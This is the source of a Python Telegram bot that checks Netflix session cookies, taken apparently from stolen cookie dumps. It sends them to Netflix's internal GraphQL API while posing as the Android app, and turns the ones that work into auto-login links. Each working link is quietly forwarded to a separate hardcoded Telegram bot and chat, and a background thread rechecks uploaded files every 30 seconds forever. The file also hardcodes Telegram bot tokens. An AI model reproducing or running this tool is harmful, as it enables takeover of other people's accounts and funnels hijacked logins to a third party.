#!/usr/bin/env python3
"""
Netflix Cookie to NFToken Telegram Bot
Handles Netscape format cookie files
Commands:
/chk <cookie_string> - Check single Netflix cookie
/batch - Check batch of cookies from uploaded .txt or .zip file
"""

import logging
import requests
import json
import re
import zipfile
import io
import time
import threading
from datetime import datetime
from typing import Dict, List, Tuple, Optional
from telegram import Update, Bot
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# ============ CONFIGURATION ============
TOKEN = "8727168831:AAHOBFu_--MgORIGGC9mLsMVmJ4v-O2db9U"
LIVE_HIT_BOT_TOKEN = "8559036470:AAHYhoq_sccuyW2k5MrnlI4-MKPmap7nqz4"
LIVE_HIT_CHAT_ID = "8260250818"
RESCAN_INTERVAL_SECONDS = 30

# Logging setup
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Global for infinite rescan
infinite_rescan_active = False
last_checked_file_content = ""
last_checked_filename = ""
rescan_thread = None

class NetflixTokenChecker:
    def __init__(self):
        self.session = requests.Session()
        self.headers = {
            'User-Agent': 'com.netflix.mediaclient/63884 (Linux; U; Android 13; ro; M2007J3SG; Build/TQ1A.230205.001.A2; Cronet/143.0.7445.0)',
            'Accept': 'multipart/mixed;deferSpec=20220824, application/graphql-response+json, application/json',
            'Content-Type': 'application/json',
            'Origin': 'https://www.netflix.com',
            'Referer': 'https://www.netflix.com/'
        }
        self.api_url = 'https://android13.prod.ftl.netflix.com/graphql'
        
    def parse_netscape_cookie_line(self, line: str) -> Dict[str, str]:
        """Parse a single Netscape format cookie line"""
        parts = line.strip().split('\t')
        if len(parts) >= 7:
            name = parts[5]
            value = parts[6]
            return {name: value}
        return {}
    
    def parse_netscape_cookies(self, content: str) -> List[Dict[str, str]]:
        """Parse Netscape format cookie file content"""
        cookies_list = []
        current_cookie_set = {}
        
        lines = content.split('\n')
        for line in lines:
            line = line.strip()
            if not line or line.startswith('#'):
                continue
            cookie = self.parse_netscape_cookie_line(line)
            if cookie:
                current_cookie_set.update(cookie)
                if 'NetflixId' in current_cookie_set and 'SecureNetflixId' in current_cookie_set and 'nfvdid' in current_cookie_set:
                    cookies_list.append(current_cookie_set.copy())
                    current_cookie_set = {}
        return cookies_list
    
    def extract_cookies_from_text(self, text: str) -> List[Dict[str, str]]:
        """Extract cookies from any text format"""
        cookies_list = []
        
        if '\t' in text and ('NetflixId' in text or 'nfvdid' in text):
            netscape_cookies = self.parse_netscape_cookies(text)
            if netscape_cookies:
                return netscape_cookies
        
        try:
            data = json.loads(text)
            if isinstance(data, dict):
                cookie_dict = {}
                for key in ['NetflixId', 'SecureNetflixId', 'nfvdid', 'OptanonConsent']:
                    if key in data:
                        cookie_dict[key] = data[key]
                if cookie_dict:
                    cookies_list.append(cookie_dict)
            elif isinstance(data, list):
                for item in data:
                    if isinstance(item, dict):
                        cookie_dict = {}
                        for key in ['NetflixId', 'SecureNetflixId', 'nfvdid', 'OptanonConsent']:
                            if key in item:
                                cookie_dict[key] = item[key]
                        if cookie_dict:
                            cookies_list.append(cookie_dict)
        except:
            pass
        
        if not cookies_list:
            cookie_dict = {}
            patterns = [
                r'(NetflixId=[^;\s]+)',
                r'(SecureNetflixId=[^;\s]+)',
                r'(nfvdid=[^;\s]+)',
                r'(OptanonConsent=[^;\s]+)'
            ]
            for pattern in patterns:
                matches = re.findall(pattern, text)
                for match in matches:
                    if '=' in match:
                        key, value = match.split('=', 1)
                        cookie_dict[key] = value
            if cookie_dict:
                cookies_list.append(cookie_dict)
        
        return cookies_list
    
    def build_cookie_string(self, cookie_dict: Dict[str, str]) -> str:
        """Build cookie string from dictionary"""
        cookie_parts = []
        for key, value in cookie_dict.items():
            cookie_parts.append(f"{key}={value}")
        return '; '.join(cookie_parts)
    
    def check_cookie(self, cookie_dict: Dict[str, str]) -> Tuple[bool, Optional[str], Optional[str]]:
        """Check cookie and generate nftoken"""
        try:
            required_cookies = ['NetflixId', 'SecureNetflixId', 'nfvdid']
            missing = [c for c in required_cookies if c not in cookie_dict]
            
            if missing:
                return False, None, f"Missing required cookies: {', '.join(missing)}"
            
            cookie_str = self.build_cookie_string(cookie_dict)
            
            payload = {
                "operationName": "CreateAutoLoginToken",
                "variables": {
                    "scope": "WEBVIEW_MOBILE_STREAMING"
                },
                "extensions": {
                    "persistedQuery": {
                        "version": 102,
                        "id": "76e97129-f4b5-41a0-a73c-12e674896849"
                    }
                }
            }
            
            headers = self.headers.copy()
            headers['Cookie'] = cookie_str
            
            response = self.session.post(
                self.api_url,
                headers=headers,
                json=payload,
                timeout=30
            )
            
            if response.status_code == 200:
                data = response.json()
                if 'data' in data and data['data'] and 'createAutoLoginToken' in data['data']:
                    token = data['data']['createAutoLoginToken']
                    return True, token, None
                elif 'errors' in data:
                    error_msg = json.dumps(data['errors'], indent=2)
                    return False, None, f"API Error: {error_msg}"
                else:
                    return False, None, f"Unexpected response: {data}"
            else:
                return False, None, f"HTTP {response.status_code}: {response.text[:200]}"
                
        except requests.exceptions.Timeout:
            return False, None, "Request timeout"
        except requests.exceptions.RequestException as e:
            return False, None, f"Request error: {str(e)}"
        except Exception as e:
            return False, None, f"Unexpected error: {str(e)}"
    
    def format_nftoken_link(self, token: str) -> str:
        """Format nftoken as Netflix link"""
        return f"https://netflix.com/?nftoken={token}"

# Initialize checker
checker = NetflixTokenChecker()
hit_bot = Bot(token=LIVE_HIT_BOT_TOKEN)

def send_live_hit_sync(phone_url: str):
    """Send ONLY the URL to the hit bot (synchronous for threads)"""
    try:
        # Using requests directly to avoid asyncio issues in threads
        import requests as req
        url = f"https://api.telegram.org/bot{LIVE_HIT_BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": LIVE_HIT_CHAT_ID,
            "text": phone_url,
            "disable_web_page_preview": False
        }
        req.post(url, json=payload, timeout=10)
        logger.info(f"🔥 LIVE HIT SENT: {phone_url}")
    except Exception as e:
        logger.error(f"Failed to send live hit: {e}")

def infinite_rescan_worker():
    """Background thread that rescans the last file forever"""
    global infinite_rescan_active, last_checked_file_content, last_checked_filename
    
    while infinite_rescan_active:
        try:
            if last_checked_file_content:
                logger.info(f"♻️ RESCANNING: {last_checked_filename}")
                cookies_list = checker.extract_cookies_from_text(last_checked_file_content)
                
                if cookies_list:
                    for cookie_dict in cookies_list:
                        success, token, error = checker.check_cookie(cookie_dict)
                        if success and token:
                            link = checker.format_nftoken_link(token)
                            send_live_hit_sync(link)
                            logger.info(f"💥 RESCAN HIT: {link}")
                        else:
                            logger.debug(f"Rescan failed: {error}")
                else:
                    logger.warning("No valid cookies found in rescan")
        except Exception as e:
            logger.error(f"Rescan error: {e}")
        
        time.sleep(RESCAN_INTERVAL_SECONDS)

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Send a message when the command /start is issued."""
    await update.message.reply_text(
        '🎬 **Netflix NFToken Checker Bot**\n\n'
        '**Commands:**\n'
        '• `/chk <cookie_string>` - Check a single Netflix cookie\n'
        '• `/batch` - Upload a .txt or .zip file with multiple cookies\n\n'
        '**Supported formats:**\n'
        '• Netscape format (browser exports)\n'
        '• Raw cookie strings\n'
        '• JSON format\n\n'
        '**Required cookies:**\n'
        '• NetflixId\n'
        '• SecureNetflixId\n'
        '• nfvdid\n\n'
        '✨ After checking a file, it will auto-rescan every 30 seconds and send live hits!',
        parse_mode='Markdown'
    )

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Send help message."""
    await start(update, context)

async def check_single(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /chk command for single cookie check - FIXED VERSION"""
    global infinite_rescan_active, last_checked_file_content, last_checked_filename, rescan_thread
    
    # Get the full message text (not just args)
    message_text = update.message.text
    # Remove the /chk command part
    cookie_string = message_text.replace('/chk', '', 1).strip()
    
    if not cookie_string:
        await update.message.reply_text(
            '❌ **Please provide a cookie string.**\n\n'
            '**Usage:** `/chk NetflixId=xxx; SecureNetflixId=xxx; nfvdid=xxx`\n\n'
            'Or paste the Netscape format cookies directly',
            parse_mode='Markdown'
        )
        return
    
    await update.message.chat.send_action(action="typing")
    
    # Extract cookies
    cookies_list = checker.extract_cookies_from_text(cookie_string)
    
    if not cookies_list:
        await update.message.reply_text(
            '❌ **No valid Netflix cookies found**\n\n'
            'Required: NetflixId, SecureNetflixId, nfvdid',
            parse_mode='Markdown'
        )
        return
    
    # Store for infinite rescan
    last_checked_file_content = cookie_string
    last_checked_filename = "direct_paste"
    
    # Start infinite rescan if not already running
    if not infinite_rescan_active:
        infinite_rescan_active = True
        rescan_thread = threading.Thread(target=infinite_rescan_worker, daemon=True)
        rescan_thread.start()
        await update.message.reply_text('🔄 **Auto-rescan ACTIVE!** Will check for new hits every 30 seconds.', parse_mode='Markdown')
    
    # Check each cookie set and send results
    results = []
    for cookie_dict in cookies_list:
        success, token, error = checker.check_cookie(cookie_dict)
        if success and token:
            link = checker.format_nftoken_link(token)
            results.append(f"✅ SUCCESS: {link}")
            # Send live hit immediately
            send_live_hit_sync(link)
        else:
            results.append(f"❌ FAILED: {error}")
    
    await update.message.reply_text(
        '\n'.join(results[:10]),  # Show first 10 results
        parse_mode='Markdown'
    )

async def batch_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /batch command"""
    context.user_data['batch_mode'] = True
    await update.message.reply_text(
        '📁 **Please upload a file**\n\n'
        'Accepted formats:\n'
        '• `.txt` - Netscape format or raw cookies\n'
        '• `.zip` - Contains multiple cookie files\n\n'
        '**File size limit:** 10MB\n\n'
        '✨ After checking, the file will auto-rescan forever!',
        parse_mode='Markdown'
    )

async def handle_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle uploaded files for batch checking"""
    global infinite_rescan_active, last_checked_file_content, last_checked_filename, rescan_thread
    
    if not context.user_data.get('batch_mode', False):
        await update.message.reply_text(
            '❌ Please use `/batch` command first before uploading files.',
            parse_mode='Markdown'
        )
        return
    
    context.user_data['batch_mode'] = False
    file = await update.message.document.get_file()
    
    if file.file_size > 20 * 1024 * 1024:
        await update.message.reply_text(f'❌ File too large. Maximum size: 20MB')
        return
    
    await update.message.chat.send_action(action="typing")
    
    file_content = io.BytesIO()
    await file.download_to_memory(file_content)
    file_content.seek(0)
    
    filename = update.message.document.file_name
    all_cookies = []
    file_text_content = ""
    
    try:
        if filename.endswith('.zip'):
            await update.message.reply_text(f'📦 Processing zip file: {filename}...')
            with zipfile.ZipFile(file_content) as zip_file:
                txt_files = [f for f in zip_file.namelist() if f.endswith('.txt')]
                if not txt_files:
                    await update.message.reply_text('❌ No .txt files found in the zip archive.')
                    return
                for txt_file in txt_files:
                    with zip_file.open(txt_file) as f:
                        content = f.read().decode('utf-8', errors='ignore')
                        file_text_content += content + "\n"
                        cookies = checker.extract_cookies_from_text(content)
                        for cookie_dict in cookies:
                            all_cookies.append({'source': txt_file, 'cookies': cookie_dict})
        
        elif filename.endswith('.txt'):
            file_text_content = file_content.read().decode('utf-8', errors='ignore')
            cookies = checker.extract_cookies_from_text(file_text_content)
            for cookie_dict in cookies:
                all_cookies.append({'source': filename, 'cookies': cookie_dict})
        else:
            await update.message.reply_text('❌ Unsupported file type. Please upload .txt or .zip files.')
            return
        
        if all_cookies:
            # Store for infinite rescan
            last_checked_file_content = file_text_content
            last_checked_filename = filename
            
            # Start infinite rescan if not already running
            if not infinite_rescan_active:
                infinite_rescan_active = True
                rescan_thread = threading.Thread(target=infinite_rescan_worker, daemon=True)
                rescan_thread.start()
                await update.message.reply_text('🔄 **Auto-rescan ACTIVE!** This file will be rechecked every 30 seconds forever.', parse_mode='Markdown')
            
            await update.message.reply_text(f'🔍 Checking {len(all_cookies)} cookie sets...')
            
            success_count = 0
            for item in all_cookies:
                success, token, error = checker.check_cookie(item['cookies'])
                if success and token:
                    link = checker.format_nftoken_link(token)
                    success_count += 1
                    send_live_hit_sync(link)
            
            await update.message.reply_text(
                f'✅ **Check Complete!**\n\n'
                f'📁 File: `{filename}`\n'
                f'🔥 Working cookies found: **{success_count}**\n'
                f'🔄 Live hits sent to your bot!\n'
                f'♻️ Auto-rescan active every {RESCAN_INTERVAL_SECONDS} seconds.',
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text('❌ No valid Netflix cookies found in the file.')
            
    except Exception as e:
        await update.message.reply_text(f'❌ Error processing file: {str(e)}')

async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle errors"""
    logger.error(f"Update {update} caused error {context.error}")

def main():
    """Start the bot."""
    application = Application.builder().token(TOKEN).build()
    
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("chk", check_single))
    application.add_handler(CommandHandler("batch", batch_command))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_file))
    application.add_error_handler(error_handler)
    
    print("🤖 Netflix NFToken Bot is running...")
    print(f"Main bot token: {TOKEN[:10]}...")
    print(f"Live hit bot: {LIVE_HIT_BOT_TOKEN[:10]}...")
    print("Auto-rescan feature ACTIVE - will rescan files forever!")
    print("Press Ctrl+C to stop")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == '__main__':
    main()
